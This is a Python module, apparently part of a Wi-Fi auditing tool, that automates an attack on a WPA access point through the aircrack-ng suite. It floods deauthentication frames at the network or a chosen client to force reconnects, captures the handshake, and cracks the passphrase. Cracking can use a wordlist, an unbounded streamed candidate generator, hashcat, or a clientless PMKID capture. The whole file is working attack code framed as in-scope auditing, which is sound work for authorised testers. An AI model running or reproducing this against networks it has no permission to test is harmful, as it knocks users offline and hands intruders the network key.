"""Capture a WPA handshake for one AP and run aircrack-ng against a wordlist.

This is the I/O edge: it shells out to the aircrack-ng suite. Injection (deauth)
needs an injection-capable adapter in monitor mode and an in-scope target.
"""
from __future__ import annotations

import contextlib
import logging
import re
import subprocess
import sys
import threading
import time
from collections.abc import Callable, Iterator
from pathlib import Path
from typing import IO

from .scan import AP

__all__ = ["capture_and_crack", "audit_target", "WordSource", "AircrackMissing"]

# What to crack with: a wordlist file path, or a factory that yields candidates
# to stream into aircrack-ng's stdin (so an unbounded sweep need not be stored).
WordSource = str | Callable[[], Iterator[str]]

logger = logging.getLogger(__name__)

_DEAUTH_SETTLE_SECONDS = 5  # let airodump lock onto the AP before deauthing
_CAPTURE_POLL_SECONDS = 5   # how often to check whether the handshake is in yet
_HANDSHAKE_CHECK_TIMEOUT = 10  # cap the detector so a prompt can never hang us
_KEY_FOUND = re.compile(r"KEY FOUND!\s*\[\s*(.*?)\s*\]")


class AircrackMissing(RuntimeError):
    """Raised when the aircrack-ng suite is not installed."""


def _deauth(bssid: str, iface: str, count: int, client: str | None = None) -> None:
    """Send `count` deauth frames to force a reconnect. A targeted deauth of an
    associated `client` (aireplay-ng -c) is more reliable than the broadcast
    form, which many clients ignore."""
    cmd = ["aireplay-ng", "--deauth", str(count), "-a", bssid]
    if client:
        logger.info("Sending %d deauth frame(s) to client %s on %s",
                    count, client, bssid)
        cmd += ["-c", client]
    else:
        logger.info("Sending %d broadcast deauth frame(s) to %s", count, bssid)
    subprocess.run([*cmd, iface], check=False)


def _has_handshake(output: str, bssid: str) -> bool:
    """True if aircrack-ng's analysis names `bssid` on a line that reports a
    handshake. Pure, so the parsing is tested without running aircrack-ng."""
    needle = bssid.lower()
    return any(needle in line.lower() and "handshake" in line.lower()
               for line in output.splitlines())


def _handshake_captured(cap: Path, bssid: str) -> bool:
    """Whether `cap` already holds a usable WPA handshake for `bssid`, so capture
    can stop early. Returns False (keep capturing) if the file is not there yet,
    or if aircrack-ng is missing, errors, or stalls -- never blocks the capture."""
    if not cap.exists():
        return False
    try:
        proc = subprocess.run(["aircrack-ng", str(cap)], check=False,
                              capture_output=True, text=True,
                              timeout=_HANDSHAKE_CHECK_TIMEOUT)
    except (FileNotFoundError, subprocess.SubprocessError):
        return False
    return _has_handshake(proc.stdout, bssid)


def _capture_handshake(ap: AP, iface: str, seconds: int, deauth: int,
                       client: str | None = None) -> Path:
    """Capture up to `seconds` of traffic for one AP, optionally deauthing to
    force a handshake, and stop as soon as a usable handshake is seen. Returns
    the .cap path. Raises AircrackMissing if airodump-ng is not installed."""
    cap_prefix = f"handshake_{ap.bssid.replace(':', '')}"
    logger.info("Capturing %s (%s) ch%s for up to %ds",
                ap.essid, ap.bssid, ap.channel, seconds)
    try:
        dump = subprocess.Popen(
            ["airodump-ng", "-c", ap.channel, "--bssid", ap.bssid,
             "-w", cap_prefix, "--output-format", "pcap", iface],
        )
    except FileNotFoundError as exc:
        raise AircrackMissing("airodump-ng not found; install aircrack-ng") from exc

    cap = Path(f"{cap_prefix}-01.cap")
    try:
        if deauth > 0:
            time.sleep(_DEAUTH_SETTLE_SECONDS)
            _deauth(ap.bssid, iface, deauth, client)
        # Poll instead of blocking the full window: the moment the 4-way
        # handshake lands we can stop, turning a 60s wait into a few seconds.
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            try:
                dump.wait(timeout=_CAPTURE_POLL_SECONDS)
                break  # airodump exited on its own
            except subprocess.TimeoutExpired:
                if _handshake_captured(cap, ap.bssid):
                    logger.info("handshake captured; stopping capture early")
                    break
    finally:
        if dump.poll() is None:
            dump.terminate()
    return cap


def _crack(cap: Path, bssid: str, wordlist: str) -> str | None:
    """Run aircrack-ng over `wordlist` against the capture. Returns the recovered
    key, or None if it is not in the list. Raises AircrackMissing if aircrack-ng
    is not installed."""
    logger.info("Running aircrack-ng on %s", cap)
    try:
        proc = subprocess.run(
            ["aircrack-ng", "-w", wordlist, "-b", bssid, str(cap)],
            check=False, text=True, capture_output=True)
    except FileNotFoundError as exc:
        raise AircrackMissing("aircrack-ng not found; install aircrack-ng") from exc
    sys.stdout.write(proc.stdout)  # keep aircrack-ng's own report visible
    if proc.stderr:
        sys.stderr.write(proc.stderr)
    match = _KEY_FOUND.search(proc.stdout)
    return match.group(1) if match else None


def _feed(stream: IO[str], candidates: Iterator[str]) -> None:
    """Write each candidate to aircrack-ng's stdin, stopping quietly when it
    closes the pipe (it exits the moment it finds the key)."""
    try:
        for candidate in candidates:
            stream.write(candidate + "\n")
        stream.flush()
    except (BrokenPipeError, OSError):
        pass  # aircrack-ng exited (key found); stop feeding
    except Exception as exc:  # a build error mid-stream must not die silently
        logger.error("wordlist generation stopped early: %s", exc)
    finally:
        with contextlib.suppress(OSError):
            stream.close()


def _crack_stream(cap: Path, bssid: str, candidates: Iterator[str]) -> str | None:
    """Stream `candidates` into `aircrack-ng -w -` instead of a file, so the list
    is never materialised and may be unbounded. A writer thread feeds stdin while
    this thread watches stdout for the key. Returns the key, or None if the
    candidates run out first. Raises AircrackMissing if aircrack-ng is missing."""
    logger.info("Running aircrack-ng on %s (streaming candidates)", cap)
    try:
        proc = subprocess.Popen(
            ["aircrack-ng", "-w", "-", "-b", bssid, str(cap)],
            stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
    except FileNotFoundError as exc:
        raise AircrackMissing("aircrack-ng not found; install aircrack-ng") from exc

    assert proc.stdin is not None and proc.stdout is not None
    writer = threading.Thread(target=_feed, args=(proc.stdin, candidates),
                              daemon=True)
    writer.start()
    key: str | None = None
    try:
        for line in proc.stdout:
            sys.stdout.write(line)  # keep aircrack-ng's own report visible
            match = _KEY_FOUND.search(line)
            if match:
                key = match.group(1)
                break
    finally:
        with contextlib.suppress(OSError):
            proc.stdout.close()
        if proc.poll() is None:
            proc.terminate()
        proc.wait()
        writer.join(timeout=1)
    return key


def audit_target(ap: AP, iface: str, source: WordSource, seconds: int,
                 deauth: int = 0, client: str | None = None,
                 use_hashcat: bool = False, use_pmkid: bool = False) -> str | None:
    """Capture a handshake for one AP and try to crack it. `source` is a wordlist
    file path, or a factory yielding candidates to stream into the cracker.
    `client` is an associated station to deauth directly (more reliable).
    `use_hashcat` cracks on the GPU (hashcat mode 22000) when the toolchain is
    present, falling back to aircrack-ng otherwise. `use_pmkid` skips the
    handshake and captures a clientless PMKID instead (always hashcat).

    Returns the recovered passphrase, or None if the handshake was not cracked.
    Raises AircrackMissing if the aircrack-ng suite is not installed."""
    if use_pmkid:
        from . import pmkid  # lazy: pmkid imports hashcat which imports this module
        return pmkid.audit_target(ap, iface, source, seconds)
    cap = _capture_handshake(ap, iface, seconds, deauth, client)
    if use_hashcat:
        from . import hashcat  # lazy: hashcat imports this module
        if hashcat.available():
            return hashcat.audit_capture(cap, source)
        logger.warning("hashcat/hcxtools not installed; using aircrack-ng instead")
    if callable(source):
        return _crack_stream(cap, ap.bssid, source())
    return _crack(cap, ap.bssid, source)


def capture_and_crack(ap: AP, iface: str, wordlist: str, seconds: int,
                      deauth: int = 0) -> Path:
    """Capture and crack one AP, returning the capture file path. Thin wrapper
    around audit_target kept for callers that want the .cap path."""
    cap = _capture_handshake(ap, iface, seconds, deauth)
    _crack(cap, ap.bssid, wordlist)
    return cap
